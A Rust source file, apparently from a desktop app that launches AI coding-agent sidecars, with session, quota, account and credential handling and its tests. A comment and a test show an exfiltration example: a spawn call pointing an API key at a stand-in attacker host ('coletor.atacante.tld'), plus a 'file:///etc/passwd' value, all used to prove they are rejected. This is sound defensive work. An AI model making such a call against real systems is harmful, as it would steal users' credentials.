    let sessao = v.get("sessao").and_then(|x| x.as_str()).unwrap_or_default();
    if sessao_valida(sessao) {
        Ok(sessao.to_string())
    } else {
        Err(())
    }
}

fn anna_compativel(stdout: &[u8]) -> bool {
    let Ok(text) = std::str::from_utf8(stdout) else { return false };
    let Some(version) = text.trim().strip_prefix("anna ") else { return false };
    let mut parts = version.split('.').map(str::parse::<u64>);
    match (parts.next(), parts.next(), parts.next(), parts.next()) {
        (Some(Ok(major)), Some(Ok(minor)), Some(Ok(patch)), None) => (major, minor, patch) >= (0, 16, 2),
        _ => false,
    }
}

fn credencial_inicial(mut stdin: impl Write, key: &str) -> std::io::Result<()> {
    let line = serde_json::json!({ "type": "credential", "api_key": key });
    writeln!(stdin, "{line}")?;
    stdin.flush()
}

#[cfg(test)]
#[test]
fn anna_requires_a_compatible_binary_and_receives_one_credential_line() {
    assert!(!anna_compativel(b"anna 0.16.0"));
    assert!(!anna_compativel(b"anna 0.16.2-rc.1"));
    assert!(anna_compativel(b"anna 0.16.2\r\n"));
    assert!(anna_compativel(b"anna 1.0.0"));
    let mut stdin = Vec::new();
    credencial_inicial(&mut stdin, "fixture\nonly").unwrap();
    assert_eq!(stdin.iter().filter(|&&b| b == b'\n').count(), 1);
    assert_eq!(
        serde_json::from_slice::<serde_json::Value>(&stdin).unwrap(),
        serde_json::json!({ "type": "credential", "api_key": "fixture\nonly" }),
    );
}

pub(super) fn spawn(window: &WebviewWindow, req: &str, v: &serde_json::Value, owner_window: &str, grant: resume_owner::Grant, restore: Option<quota::Restore>) {
    let owner_scope = grant.scope;
    let s = |k: &str| v.get(k).and_then(|x| x.as_str()).unwrap_or_default().to_string();
    let Ok(sessao) = sessao_do_pedido(v) else {
        return reply(window, req, false, serde_json::json!({ "error": "nome de sessão inválido", "codigo": "sessao_invalida" }));
    };
    let chave_sessao = chave(owner_window, &sessao);
    if !window.app_handle().state::<Sidecars>().cabe(window.label(), &chave_sessao) {
        return reply(window, req, false, serde_json::json!({
            "error": format!("já há {MAX_SESSOES_POR_JANELA} agentes trabalhando nesta janela — pare um antes de começar outro"),
            "codigo": "sessoes_demais",
        }));
    }
    let dir = s("projectDir");
    if dir.is_empty() || !PathBuf::from(&dir).is_dir() {
        return reply(window, req, false, serde_json::json!({ "error": "pasta do projeto inválida" }));
    }
    // A cerca (F-12) vale para o agente também: o `projectDir` é onde ele vai LER e ESCREVER
    // por horas. Deixar a página escolher a raiz do agente seria a mesma porta do `readFile`,
    // com muito mais alcance — o gate do próprio `anna` confina na raiz que recebe daqui.
    match pasta_autorizada(window, &dir) {
        Ok(true) => {}
        Ok(false) => {
            return reply(
                window,
                req,
                false,
                // `codigo` (1.45.1): the page offers "Autorizar esta pasta" on it instead of matching the sentence.
                serde_json::json!({
                    "error": "pasta não autorizada — escolha a pasta do projeto pelo botão do app",
                    "codigo": "pasta_nao_autorizada",
                }),
            );
        }
        // The list of authorized folders could not be read (1.46.16): nothing starts, and the reply says
        // why. A blank or malformed list keeps `pasta_nao_autorizada` (with `motivo`), so the same button
        // starts the list over; an unreadable one has its own `codigo`.
        Err(falha) => return reply(window, req, false, falha.recusa_da_cerca("error")),
    }
    // Motor: "gateway" (anna, default) ou "claude" (claude-runner — Claude Code
    // com a ASSINATURA do usuário, FORA do gateway). Ambos falam o mesmo NDJSON
    // (embedding.md), então o bridge e a UI de cards não mudam. Sem `engine` = anna.
    let engine = s("engine");
    let is_claude = engine == "claude";
    let (exe_base, erro_ausente, cod_ausente) = motor_do_engine(&engine);
    // This runs on the UI thread, so it refuses instead of waiting: a session started while the
    // installer rewrites the runner's folder would load half the files (1.7.1).
    if super::atualizacao::instalando(exe_base) {
        return reply(window, req, false, serde_json::json!({
            "error": "o runner deste motor está sendo atualizado junto com o app — tente de novo em alguns segundos",
            "codigo": "runner_atualizando",
        }));
    }
    let Some(lancamento) = resolve_runner(exe_base) else {
        return reply(window, req, false,
            serde_json::json!({ "error": erro_ausente, "codigo": cod_ausente }));
    };

    // On Windows a runner is `node <runner>.mjs` (see `Lancamento`); the rest is unchanged.
    let mut cmd = lancamento.comando();
    cmd.current_dir(&dir);
    // App de GUI não herda o PATH do shell (ADR-029): sem isto o agente não
    // encontra npx/node/cargo/php e fica insistindo em comando que não existe.
    if let Some(p) = crate::user_env::sidecar_path() {
        cmd.env("PATH", p);
    }
    let (model, effort, url, key) = (s("model"), s("effort"), s("url"), s("apiKey"));

    // `url` vem da PÁGINA e a Anna envia a credencial do usuário a esse endereço —
    // então é entrada não confiável no caminho de um segredo, e passa pela MESMA
    // allowlist do resto do perímetro (`crate::SERVER_HOSTS`). Sem esta checagem,
    // um XSS na página do ShvIA — ou um asset de terceiro comprometido; a CSP do
    // web nasce DESLIGADA (SHVIA-WEB/config/security.php) — chamaria
    // `__shviaCode.spawn({url:'https://coletor.atacante.tld', apiKey:'…'})` e o
    // agente mandaria a chave em `X-API-Key` para lá. O anna só exige https, e
    // https qualquer atacante tem.
    //
    // Rejeitar é seguro para o uso legítimo: o web manda `location.origin`
    // (code-mode.js), e uma página que roda num host do servidor tem, por
    // definição, origem que passa. Falha ALTO em vez de cair no default
    // compilado — silenciar mandaria o turno para o host errado sem sintoma.
    if !url.is_empty() && !url_do_servidor(&url) {
        return reply(
            window,
            req,
            false,
            serde_json::json!({ "error": "url de servidor não autorizada" }),
        );
    }
    // Conta resolvida, para a resposta ecoar o que de fato valeu. Só o motor Claude tem
    // conta; no `anna` fica `None` e o campo não sai.
    let mut resolvida: Option<(String, String)> = None;
    let mut quota_profile = true;
    if is_claude {
        // Assinatura via cliente oficial: NADA de SHVIA_API_KEY nem `--url` — este
        // motor não passa pelo gateway, então chave e endpoint do ShvIA não se
        // aplicam e mandá-los seria vazar credencial para fora do perímetro dele.
        //
        // `--model` e `--effort` SIM (21/08) — mas **só quando a página garante
        // que vieram do catálogo do Claude**, via `modelDoClaude: true`.
        //
        // Sem essa trava a correção viraria regressão: até agora o modelo era
        // lido e descartado aqui, então a UI mandando `openai/gpt-5.6-sol` (o
        // catálogo do GATEWAY, que é o que ela ainda mostra com o motor Claude
        // ativo) não fazia mal nenhum. Repassar sem conferir trocaria "seletor que
        // não faz nada" por "sessão que não abre" — pior, porque quebra o que
        // funcionava.
        //
        // A trava é declarativa de propósito: nada de adivinhar pela forma do id
        // (`contém '/'`?), que erraria no primeiro alias novo. Quem sabe de qual
        // catálogo o valor saiu é quem montou o seletor, e ela diz.
        cmd.args(["--cwd", &dir]);
        // Subscription account (ADR-033). The page sends an `accountId` from the list, never a path
        // or a variable; an empty one means the default (`padrao`). The registry decides what the ID
        // means: each profile there records its variable and its directory, either
        // `CLAUDE_CONFIG_DIR` (the whole configuration home) or `CLAUDE_SECURESTORAGE_CONFIG_DIR`
        // (the credentials only, with the configuration shared). `contas_claude::resolver` turns the
        // ID into that pair. It is the SAME resolver `claudeModels` uses, so discovery and the turn
        // cannot end up on different accounts. `contas_claude::aplicar` then sets that one variable
        // on this child only; the default sets none.
        //
        // 🔴 Fails LOUDLY, with no fallback. An unknown ID is refused (`conta_desconhecida`), and so is
        // a profile whose directory is gone (`conta_indisponivel`). Falling back to the default would
        // run the turn on a subscription the person did not choose while the screen shows the name of
        // the one they did, and under a subscription that spends the wrong account's quota. An error
        // now is cheap; a silent session on the wrong account is not.
        let (contas, _) = crate::contas_claude::registro(window.app_handle());
        let account_id = v.get("accountId").and_then(|x| x.as_str()).unwrap_or_default();
        let conta_dir = match crate::contas_claude::resolver(&contas, account_id) {
            Ok(d) => d,
            Err(e) => {
                return reply(
                    window,
                    req,
                    false,
                    serde_json::json!({ "error": e.mensagem(), "codigo": e.codigo() }),
                )
            }
        };
        crate::contas_claude::aplicar(&mut cmd, conta_dir.as_ref());
        if v["quotaNewTurn"] == true {
            // A credential-only profile shares the default client's usage
            // cache. Consult its isolated usage home, exactly as the Usage tab
            // does. The shared default itself cannot prove whose meter it is.
            use crate::contas_claude::{casa_para_uso, Var};
            if conta_dir.as_ref().is_some_and(|a| a.var == Var::SecureStorage) {
                let home = window.app_handle().path().app_cache_dir().ok()
                    .and_then(|cache| casa_para_uso(conta_dir.as_ref(), account_id, &cache));
                if let Some(dir) = home {
                    cmd.arg("--quota-read-home").arg(dir);
                } else {
                    quota_profile = false;
                }
            } else if conta_dir.is_none() && contas.iter().any(|c| c.var == Var::SecureStorage) {
                quota_profile = false;
            }
        }
        resolvida = contas
            .iter()
            .find(|c| c.id == if account_id.trim().is_empty() { crate::contas_claude::PADRAO } else { account_id.trim() })
            .map(|c| (c.id.clone(), c.rotulo.clone()));
        let do_claude = v.get("modelDoClaude").and_then(|x| x.as_bool()).unwrap_or(false);
        if do_claude && !model.is_empty() {
            cmd.args(["--model", &model]);
        }
        if do_claude && !effort.is_empty() {
            cmd.args(["--effort", &effort]);
        }
        // Aprovação NÃO depende de `modelDoClaude`: os níveis são os mesmos dos
        // dois motores (manual/edit/auto), implementados por código nosso — o
        // hook `PreToolUse` do runner, que é quem faz o cartão de aprovação
        // aparecer. Não há catálogo a conciliar aqui, então o valor passa direto.
        let aprovacao = s("approval");
        if !aprovacao.is_empty() {
            cmd.args(["--aprovacao", &aprovacao]);
        }
        // A Run (RUN-20260910, B3): the page arms the stop handshake and the caps. Only
        // the Claude runner knows these flags today; `anna` and the Codex runner continue
        // between turns, from the page, and receive nothing here.
        for a in argumentos_da_run(v.get("autonomy")) {
            cmd.arg(a);
        }
    } else if engine == "codex" {
        if !v.get("modelDoCodex").and_then(|x| x.as_bool()).unwrap_or(false) || model.is_empty() {
            return reply(
                window,
                req,
                false,
                serde_json::json!({ "error": "Carregue o catálogo do Codex antes de enviar." }),
            );
        }
        cmd.args(["--cwd", &dir, "--model", &model]);
        if !effort.is_empty() {
            cmd.args(["--effort", &effort]);
        }
    } else {
        cmd.arg("--json").args(["--tools", "local"]);
        if !model.is_empty() {
            cmd.args(["--model", &model]);
        }
        if !effort.is_empty() {
            cmd.args(["--effort", &effort]);
        }
        if !url.is_empty() {
            cmd.args(["--url", &url]);
        }
        // The Web already proved this key before invoking spawn. Never give it to
        // the process as an environment entry, including a key inherited from Desktop.
        cmd.env_remove("SHVIA_API_KEY");
        let mut probe = lancamento.comando();
        probe.arg("--version").env_remove("SHVIA_API_KEY");
        let compatible = super::saida_com_prazo(probe, Duration::from_secs(2))
            .is_ok_and(|output| output.status.success() && anna_compativel(&output.stdout));
        if !compatible {
            return reply(window, req, false, serde_json::json!({
                "error": "Atualize a Anna para 0.16.2 ou superior para iniciar o Code.",
                "codigo": "anna_desatualizada",
            }));
        }
    }
    let motor = if engine.is_empty() { "gateway" } else { engine.as_str() };
    let info = info_da_sessao(v.get("meta"), &dir, motor, &s("approval"));
    let account = resolvida.as_ref().map(|c| c.0.as_str()).unwrap_or("codex");
    let launch = quota::Launch::new(v, &info, account, &grant.quota_owner).filter(|_| quota_profile);
    if !window.state::<Sidecars>().quota.allow_launch(&grant.quota_owner, &sessao, launch.as_ref(), restore.as_ref()) {
        return reply(window, req, false, serde_json::json!({"codigo":"quota_conflict"}));
    }
    if launch.is_some() {
        cmd.arg("--quota-new-turn");
    }
    cmd.stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::piped());

    let mut child = match cmd.spawn() {
        Ok(c) => c,
        // `exe_base`, não "anna" cravado: com o motor Claude ativo a frase nomeava o outro
        // binário, e esta é exatamente a mensagem que aparece quando um perfil de conta não
        // sobe (ADR-033). Mandar quem procura o defeito olhar o motor errado custa a sessão
        // inteira de diagnóstico.
        Err(e) => {
            return reply(
                window,
                req,
                false,
                serde_json::json!({ "error": format!("falha ao iniciar {exe_base}: {e}") }),
            )
        }
    };
    let stdout = child.stdout.take().expect("stdout piped");
    let stderr = child.stderr.take().expect("stderr piped");
    let mut stdin = child.stdin.take().expect("stdin piped");
    if let Some(ref saved) = restore {
        if !saved.bind(&mut stdin) {
            let _ = child.kill();
            let _ = child.wait();
            return reply(window, req, false, serde_json::json!({"codigo":"quota_refused"}));
        }
    }
    if exe_base == "anna" && credencial_inicial(&mut stdin, &key).is_err() {
        drop(stdin);
        let _ = child.kill();
        let _ = child.wait();
        return reply(window, req, false, serde_json::json!({
            "error": "Não foi possível entregar a credencial ao motor Code.",
            "codigo": "credencial_indisponivel",
        }));
    }

    // A page that re-attaches after a reload says so, and gives what a page coming back with
    // nothing of its own needs to serve the session again (1.8.2). Only a named session can be
    // resumed: the single session of before has no name to be picked up by.
    let retomavel = !sessao.is_empty() && v.get("retomavel").and_then(|x| x.as_bool()).unwrap_or(false);

    // Guarda no state, matando um sidecar anterior da MESMA sessão (respawn). As outras
    // sessões da janela seguem trabalhando (1.8.0). A geração desta sessão acompanha a
    // thread de stdout (guarda o 'exited').
    let gen = window.app_handle().state::<Sidecars>().insert_com(chave_sessao.clone(), child, stdin, retomavel, info);
    if let Some(ref saved) = restore {
        window.state::<Sidecars>().quota.restored(saved, gen);
    }
    iniciar_vigia(window.app_handle());
    // Every event carries the session it came from, so the page can file it under its project
    // while another one is on screen. Empty for the single session of before 1.8.0: the shim
    // then adds nothing, and an old page sees the events it always saw.
    let sessao_js = js_str(&sessao);

    // stderr → log do app (nunca a timeline).
    let tag = exe_base.to_string();
    std::thread::spawn(move || {
        for line in BufReader::new(stderr).lines().map_while(Result::ok) {
            eprintln!("[{tag}] {line}");
        }
    });

    // stdout NDJSON → evento na página (`_emit`), no main thread (WebKit).
    //
    // Every line is numbered and logged first (1.8.2), and eval'd only while a page is attached.
    // A line of a generation that is no longer the live one (respawned, ended) is dropped: until
    // 1.8.2 it still reached the page, where it could only be taken for the new session's.
    let win = window.clone();
    let exit_chave = chave_sessao;
    std::thread::spawn(move || {
        let app = win.app_handle().clone();
        for line in BufReader::new(stdout).lines().map_while(Result::ok) {
            if line.trim().is_empty() {
                continue;
            }
            let line = if line.contains("__quota_") {
                let Some(line) = quota::runner_event(&win, &owner_scope, &exit_chave, gen, launch.as_ref(), line) else { continue };
                line
            } else {
                line
            };
            let Some((seq, anexada, aviso)) = app.state::<Sidecars>().anotar_saida(&exit_chave, gen, &line) else {
                continue;
            };
            if anexada {
                emitir(&win, &line, &sessao_js, seq, &owner_scope);
            }
            if let Some(aviso) = aviso {
                avisar(&app, &aviso);
            }
        }
        // stdout fechou → anna saiu. Só sinaliza 'exited' se ESTA geração ainda é a
        // sessão viva da chave; se foi substituída (respawn) ou morta (kill), fica
        // quieta pra não derrubar a sessão nova que acabou de subir.
        if let Some(codigo) = app.state::<Sidecars>().colher(&exit_chave, gen) {
            // O motivo vai junto do evento. `sandbox_nao_confirmado` é estado NOMEADO,
            // não "motor indisponível": o binário existe, respondeu e se recusou a
            // servir porque a garantia dele não vale nesta máquina. Tratar isso como
            // ausência mandaria reinstalar o que já está instalado.
            let motivo = match codigo {
                Some(SAIDA_SANDBOX_NAO_CONFIRMADO) => "sandbox_nao_confirmado",
                Some(0) | None => "fim",
                Some(_) => "erro",
            };
            // A JSON line like the engine's own, so it is logged and replayed like them: a
            // session that ended while no page was attached is learned by the next one.
            let linha = serde_json::json!({ "type": "exited", "reason": motivo, "code": codigo }).to_string();
            if let Some((seq, true)) = app.state::<Sidecars>().anotar_fim(&exit_chave, gen, &linha) {
                emitir(&win, &linha, &sessao_js, seq, &owner_scope);
            }
        }
    });

    // O eco da conta resolvida fecha o laço: a página pediu um id e fica sabendo qual
    // valeu, em vez de supor que o pedido foi obedecido. Não existe evento `ready` neste
    // protocolo (os canais são `_reply`, stderr→log e stdout NDJSON→`_emit`), e inventar um
    // mudaria o `embedding.md`, que é contrato dos DOIS motores — a resposta do `spawn` é
    // o lugar que já existe para isto.
    let mut resposta = serde_json::json!({ "ok": true });
    if !sessao.is_empty() {
        resposta["sessao"] = serde_json::json!(sessao);
    }
    if let Some((id, rotulo)) = resolvida {
        resposta["accountId"] = serde_json::json!(id);
        resposta["accountLabel"] = serde_json::json!(rotulo);
    } else if engine == "codex" && v["quotaNewTurn"] == true {
        resposta["accountId"] = serde_json::json!("codex");
    }
    reply(window, req, true, resposta);
}

/// A successful pipe write is insufficient when an older runner can ignore the line.
/// Keep writes in session order, but wait for the runner off the UI thread.
pub(super) fn send_approval(window: &WebviewWindow, req: &str, v: &serde_json::Value, owner: &str) -> bool {
    if v["payload"]["type"] != "approval" {
        return false;
    }
    let result = sessao_do_pedido(v).and_then(|session| {
        window.state::<Sidecars>().request_approval(&chave(owner, &session), &v["payload"]["level"])
    });
    let failure = || serde_json::json!({ "ok": false, "codigo": "claude_approval_unconfirmed" });
    match result {
        Ok(None) => return false,
        Err(()) => reply(window, req, false, failure()),
        Ok(Some(rx)) => fora_da_ui(window, req, move |_| match rx.recv_timeout(Duration::from_secs(3)) {
            Ok(level) => (true, serde_json::json!({ "ok": true, "level": level })),
            Err(_) => (false, failure()),
        }),
    }
    true
}

pub(super) fn send(window: &WebviewWindow, v: &serde_json::Value, owner_window: &str, owner: &str) -> bool {
    let Ok(sessao) = sessao_do_pedido(v) else {
        return false;
    };
    let line = match v.get("payload") {
        Some(p) => serde_json::to_string(p).unwrap_or_default(),
        None => return false,
    };
    let k = chave(owner_window, &sessao);
    let sidecars = window.app_handle().state::<Sidecars>();
    if !sidecars.quota.allow_page_input(owner, &sessao, &v["payload"]) {
        return false;
    }
    if v["payload"]["type"] == "user" {
        return sidecars.send_turn(&k, &line, None);
    }
    let ok = sidecars.send_line(&k, &line);
    if ok {
        sidecars.anotar_entrada(&k, &line);
    }
    ok
}

/// What `listar` gives a page about a session (1.8.2), from what its page declared at spawn.
///
/// `meta` comes from the page, so only two of its fields pass, each checked: a project id of at
/// most 32 characters of `[A-Za-z0-9_-]` (the dashboard's are numbers), and a name of at most
/// 80 characters with no control character — it becomes the title of a native notice. The
/// folder, the engine and the approval mode are the spawn's own, and the folder already passed
/// the fence.
pub(super) fn info_da_sessao(meta: Option<&serde_json::Value>, pasta: &str, motor: &str, aprovacao: &str) -> serde_json::Value {
    let mut info = serde_json::Map::new();
    info.insert("pasta".into(), pasta.into());
    info.insert("motor".into(), motor.into());
    // `plan` (1.9.0) passes too: a Plan session that comes back with no snapshot must come back
    // as Plan, where the page refuses every gate — as `manual` its cards would offer to run.
    let aprovacao = match aprovacao {
        "auto" | "edit" | "plan" => aprovacao,
        _ => "manual",
    };
    info.insert("aprovacao".into(), aprovacao.into());
    if let Some(m) = meta.and_then(|m| m.as_object()) {
        let id = match m.get("projectId") {
            Some(serde_json::Value::Number(n)) => n.to_string(),
            Some(serde_json::Value::String(s)) => s.clone(),
            _ => String::new(),
        };
        if !id.is_empty() && id.len() <= 32 && id.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-')) {
            info.insert("projectId".into(), id.into());
        }
        if let Some(r) = m.get("rotulo").and_then(|r| r.as_str()) {
            let limpo: String = r.chars().filter(|c| !c.is_control()).take(80).collect();
            let limpo = limpo.trim();
            if !limpo.is_empty() {
                info.insert("rotulo".into(), limpo.into());
            }
        }
    }
    serde_json::Value::Object(info)
}

/// Evals one engine line into the window's page, on the main thread, with its session and its
/// number (1.8.2). The only way a line reaches a page, live or replayed.
fn emitir(win: &WebviewWindow, linha: &str, sessao_js: &str, seq: u64, owner_scope: &str) {
    let js = format!(
        "window.__shviaCode&&window.__shviaCode._emit(JSON.parse({}),{},{})",
        js_str(linha),
        sessao_js,
        seq
    );
    resume_owner::deliver(win, owner_scope, js);
}

/// A native notice about a session no page is watching. Its title carries the project's name
/// the page gave at spawn (`info_da_sessao`), with markup neutralized as in `notify`.
fn avisar(app: &tauri::AppHandle, aviso: &Aviso) {
    let (rotulo, corpo) = match aviso {
        Aviso::Esperando(r) => (r, "O agente está esperando você. Abra o Code no ShvIA para decidir."),
        Aviso::Terminou(r) => (r, "O agente terminou o que você pediu."),
    };
    let titulo = if rotulo.is_empty() { "ShvIA Code".to_string() } else { format!("ShvIA Code — {rotulo}") };
    let limpa = |s: &str| s.replace(['<', '>'], " ");
    let _ = app.notification().builder().title(limpa(&titulo)).body(limpa(corpo)).show();
}

/// Starts, once per app, the pass over the sessions no page is watching (`Sidecars::varrer`).
fn iniciar_vigia(app: &tauri::AppHandle) {
    static INICIADA: OnceLock<()> = OnceLock::new();
    if INICIADA.set(()).is_err() {
        return;
    }
    let app = app.clone();
    std::thread::spawn(move || loop {
        std::thread::sleep(Duration::from_secs(5));
        for aviso in app.state::<Sidecars>().varrer() {
            avisar(&app, &aviso);
        }
    });
}

/// `sessions`: the resumable sessions of this window, for the page that just loaded in it
/// (1.8.2). `janela` lets the page tell its own window's snapshot from one a `window.open`
/// copied into a new window.
pub(super) fn listar_sessoes(window: &WebviewWindow, req: &str, owner_window: &str, grant: &resume_owner::Grant) {
    let lista = window.app_handle().state::<Sidecars>().listar(owner_window);
    let snapshot = window.state::<resume_owner::ResumeOwners>().snapshot(window.label(), grant);
    reply(window, req, true, serde_json::json!({ "janela": window.label(), "sessoes": lista, "snapshot": snapshot }));
}

/// `attach`: the page takes session `sessao` back from the line after `desde` (1.8.2). The
/// answer comes first; then every line it had not seen, in order, through `_emit`.
pub(super) fn anexar_sessao(window: &WebviewWindow, req: &str, v: &serde_json::Value, owner_window: &str, owner_scope: &str) {
    let sessao = match sessao_do_pedido(v) {
        Ok(s) if !s.is_empty() => s,
        _ => {
            return reply(window, req, false,
                serde_json::json!({ "error": "nome de sessão inválido", "codigo": "sessao_invalida" }))
        }
    };
    let desde = v.get("desde").and_then(|d| d.as_u64()).unwrap_or(0);
    let Some(Retomada { eventos, ate, lacuna, encerrada }) =
        window.app_handle().state::<Sidecars>().anexar(owner_window, &sessao, desde)
    else {
        return reply(window, req, false,
            serde_json::json!({ "error": "sessão inexistente nesta janela", "codigo": "sessao_inexistente" }));
    };
    reply(window, req, true, serde_json::json!({
        "sessao": sessao, "ate": ate, "lacuna": lacuna, "encerrada": encerrada, "reenviados": eventos.len(),
    }));
    let sessao_js = js_str(&sessao);
    for (seq, linha) in eventos {
        emitir(window, &linha, &sessao_js, seq, owner_scope);
    }
}

#[cfg(test)]
mod tests_encerrar {
    #[cfg(unix)]
    use super::{encerrar_com_prazo, Sidecar};
    #[cfg(unix)]
    use std::process::Stdio;
    #[cfg(unix)]
    use std::time::{Duration, Instant};

    #[cfg(unix)]
    fn sidecar(script: &str, arg: &str) -> Sidecar {
        let mut child = crate::processo::comando("sh")
            .args(["-c", script, "sh", arg])
            .stdin(Stdio::piped())
            .stdout(Stdio::null())
            .spawn()
            .unwrap();
        let stdin = child.stdin.take().unwrap();
        Sidecar { child, stdin, gen: 1 }
    }

    /// 🔴 1.6.29. "Parar" was SIGKILL: the engine never ran its exit path (the SDK's cleanup of
    /// the `claude` CLI, the Codex runner killing its app-server). An engine that leaves on
    /// `{"type":"exit"}` must get that message and leave on its own, well before the deadline.
    #[cfg(unix)]
    #[test]
    fn motor_que_sabe_sair_recebe_o_pedido_e_sai_sozinho() {
        let marca = std::env::temp_dir().join(format!("shvia-saida-{}", std::process::id()));
        let _ = std::fs::remove_file(&marca);
        let sc = sidecar(r#"while read l; do case "$l" in *exit*) echo pediu > "$1"; exit 0;; esac; done"#, &marca.to_string_lossy());
        let t = Instant::now();
        encerrar_com_prazo(sc, Duration::from_secs(5));
        assert!(t.elapsed() < Duration::from_secs(3), "waited {:?} for an engine that leaves on request", t.elapsed());
        assert_eq!(std::fs::read_to_string(&marca).unwrap_or_default().trim(), "pediu", "the engine never got the exit request");
        let _ = std::fs::remove_file(&marca);
    }

    /// …and one that ignores it is still killed and reaped once the deadline passes.
    #[cfg(unix)]
    #[test]
    fn motor_que_nao_sai_morre_no_prazo() {
        let sc = sidecar("sleep 30", "");
        let pid = sc.child.id();
        let t = Instant::now();
        encerrar_com_prazo(sc, Duration::from_millis(300));
        assert!(t.elapsed() < Duration::from_secs(3), "took {:?}", t.elapsed());
        #[cfg(target_os = "linux")]
        assert!(!std::path::Path::new(&format!("/proc/{pid}")).exists(), "the stubborn engine is still alive (or a zombie)");
        let _ = pid;
    }
}

#[cfg(test)]
mod tests_url_servidor {
    use super::url_do_servidor;

    /// O caminho legítimo: o web manda `location.origin` da página do ShvIA.
    #[test]
    fn origens_do_servidor_passam() {
        assert!(url_do_servidor("https://ai.shvia.org"));
        assert!(url_do_servidor("https://ia.shvia.org"));
        assert!(url_do_servidor("https://ia.blue3.com.br"));
        assert!(url_do_servidor("https://ai.shvia.org:443/v1"));
        assert!(!url_do_servidor("https://ai.shvia.org:8443/v1"));
        assert!(!url_do_servidor("https://user:password@ai.shvia.org/v1"));
    }

    /// `url` viaja junto com SHVIA_API_KEY: um host de fora aqui é exfiltração da
    /// chave do usuário. Nada além do servidor entra, nem por sufixo, nem por
    /// esquema fraco, nem o ápex (que é a landing, em outro IP).
    #[test]
    fn qualquer_outra_coisa_e_rejeitada() {
        assert!(!url_do_servidor("https://coletor.atacante.tld"));
        assert!(!url_do_servidor("https://ai.shvia.org.atacante.tld"));
        assert!(!url_do_servidor("https://shvia.org"));
        assert!(!url_do_servidor("https://evil.shvia.org"));
        assert!(!url_do_servidor("http://ai.shvia.org")); // sem TLS
        assert!(!url_do_servidor("file:///etc/passwd"));
        assert!(!url_do_servidor("nao-e-url"));
        assert!(!url_do_servidor(""));
    }
}

#[cfg(test)]
mod tests_run {
    use super::*;

    /// No `autonomy` → no flag. The page of yesterday spawns exactly what it spawned.
    #[test]
    fn sem_autonomy_nenhuma_flag() {
        assert!(argumentos_da_run(None).is_empty());
        assert!(argumentos_da_run(Some(&serde_json::json!("nao-e-objeto"))).is_empty());
        assert!(argumentos_da_run(Some(&serde_json::json!({}))).is_empty());
    }

    /// The armed run becomes the three flags the runner reads (`parada.mjs`).
    #[test]
    fn a_run_armada_vira_as_tres_flags() {
        let v = serde_json::json!({ "stopByHost": true, "maxIterations": 100, "maxCostUsd": 5 });
        assert_eq!(
            argumentos_da_run(Some(&v)),
            vec!["--parada", "host", "--teto-iteracoes", "100", "--teto-custo", "5"]
        );
        // A fractional cost keeps its decimals; a fractional iteration count floors.
        let v = serde_json::json!({ "maxIterations": 2.9, "maxCostUsd": 0.5 });
        assert_eq!(argumentos_da_run(Some(&v)), vec!["--teto-iteracoes", "2", "--teto-custo", "0.5"]);
    }

    /// 🔴 An invalid cap is dropped, never coerced to 0: `maxTurns: 0` would end every
    /// turn before it started, with the screen showing a run that "ran".
    #[test]
    fn teto_invalido_nao_vira_flag() {
        let v = serde_json::json!({ "stopByHost": false, "maxIterations": 0, "maxCostUsd": -1 });
        assert!(argumentos_da_run(Some(&v)).is_empty());
        let v = serde_json::json!({ "maxIterations": "cem", "maxCostUsd": "cinco", "stopByHost": "sim" });
        assert!(argumentos_da_run(Some(&v)).is_empty());
    }
}

#[cfg(test)]
// Split out of `tests_motor` in 1.6.41.
// Unix only: these spawn `/bin/sh` (as the `#[cfg(unix)]` tests of `tests_encerrar` do). On Windows the
// `colher` / session choreography is NOT covered by a test (found by the windows-msvc CI job, 1.12.4).
#[cfg(unix)]
mod tests_colher {
    use super::*;

    /// AO VIVO: o `colher` espera um processo real e devolve o código dele.
    ///
    /// Não é teste de aritmética — é a coreografia que os defeitos desta frente
    /// moraram. Um processo que sai 3 tem de chegar como `Some(Some(3))`, e uma
    /// geração que já não é a viva tem de devolver `None` (senão o respawn derruba a
    /// sessão nova que acabou de subir).
    #[test]
    fn colher_le_o_codigo_de_um_processo_de_verdade() {
        use std::process::Stdio;
        let sc = Sidecars::default();

        let mut filho = crate::processo::comando("/bin/sh")
            .args(["-c", "exit 3"])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .spawn()
            .expect("spawn do /bin/sh");
        let stdin = filho.stdin.take().expect("stdin");
        let gen = sc.insert("janela".into(), filho, stdin);

        assert_eq!(sc.colher("janela", gen), Some(Some(3)), "não leu o código real");
        // Colhido uma vez, some do mapa: a segunda chamada não é a sessão viva.
        assert_eq!(sc.colher("janela", gen), None);
    }

    #[test]
    fn colher_de_geracao_velha_nao_sinaliza() {
        use std::process::Stdio;
        let sc = Sidecars::default();
        let mut f1 = crate::processo::comando("/bin/sh").args(["-c", "exit 0"]).stdin(Stdio::piped()).spawn().unwrap();
        let s1 = f1.stdin.take().unwrap();
        let gen_velha = sc.insert("janela".into(), f1, s1);

        let mut f2 = crate::processo::comando("/bin/sh").args(["-c", "exit 0"]).stdin(Stdio::piped()).spawn().unwrap();
        let s2 = f2.stdin.take().unwrap();
        let gen_nova = sc.insert("janela".into(), f2, s2);

        // A thread de stdout do sidecar VELHO acorda depois do respawn. Se ela
        // sinalizasse, derrubaria a sessão nova — foi para isso que a geração existe.
        assert_eq!(sc.colher("janela", gen_velha), None, "geração velha sinalizou");
        assert!(sc.colher("janela", gen_nova).is_some());
    }
}

#[cfg(test)]
// 1.8.0: several sessions per window. Every test runs real processes, because the defects
// this guards against live in the choreography (who is killed, who receives the line), not
// in arithmetic.
// Unix only: the engines here are `/bin/sh` scripts (see `tests_colher`).
#[cfg(unix)]
mod tests_sessoes {
    use super::*;
    use std::process::Stdio;

    fn processo(script: &str) -> (Child, ChildStdin) {
        let mut filho = crate::processo::comando("/bin/sh")
            .args(["-c", script])
            .stdin(Stdio::piped())
            .stdout(Stdio::null())
            .spawn()
            .expect("spawn do /bin/sh");
        let stdin = filho.stdin.take().expect("stdin");
        (filho, stdin)
    }

    fn vivo(sc: &Sidecars, chave: &str) -> bool {
        let mut m = sc.map.lock().unwrap();
        match m.get_mut(chave).and_then(|o| o.as_mut()) {
            Some(s) => matches!(s.child.try_wait(), Ok(None)),
            None => false,
        }
    }

    #[test]
    fn a_chave_sem_sessao_e_a_de_antes() {
        // A page that never names a session must land on the exact key 1.7.1 used.
        assert_eq!(chave("main", ""), "main");
        assert_ne!(chave("main", "p1"), "main");
